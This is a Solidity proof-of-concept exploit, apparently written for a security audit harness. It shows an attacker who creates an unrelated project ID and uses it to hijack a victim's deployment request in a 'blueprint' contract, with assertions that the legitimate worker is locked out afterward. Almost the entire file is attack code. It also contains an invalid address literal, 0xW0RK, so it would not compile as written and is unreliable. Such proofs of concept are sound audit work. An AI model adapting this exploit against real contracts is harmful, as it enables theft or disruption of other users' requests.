// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_446_L04_r1 is ExhibitHarness {
    function _createVictimRequest(address victim, bytes32 pid, string memory proposal, string memory server)
        private
        returns (bytes32)
    {
        vm.prank(victim);
        return blueprint.createProjectIDAndDeploymentRequest(pid, proposal, server);
    }

    function exploit() internal override {
        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        address worker = address(0xW0RK);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        bytes32 pid1 = keccak256("victimProject1");
        bytes32 pid2 = keccak256("victimProject2");
        bytes32 req1 = _createVictimRequest(victim, pid1, "proposal1", "server1");
        bytes32 req2 = _createVictimRequest(victim, pid2, "proposal2", "server2");

        // Legitimate worker picks up req1 before attack.
        vm.prank(worker);
        bool okBefore = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "before probe failed");

        // Attacker creates an unrelated project to satisfy hasProject.
        vm.prank(attacker);
        bytes32 attackerPid = blueprint.createProjectID();

        // Attacker picks up victim's req2 using attacker's own projectId.
        vm.prank(attacker);
        bool bypassOk = _bypass(
            "attackerPicksVictimRequestViaOwnProject",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", attackerPid, req2)
        );
        assertTrue(bypassOk, "bypass failed");

        (, address deployWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(deployWorker, attacker, "attacker did not pick up victim request");

        // Fresh legitimate worker attempt on req2 must now revert.
        vm.prank(worker);
        bool okAfter = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "after probe should fail");
    }
}
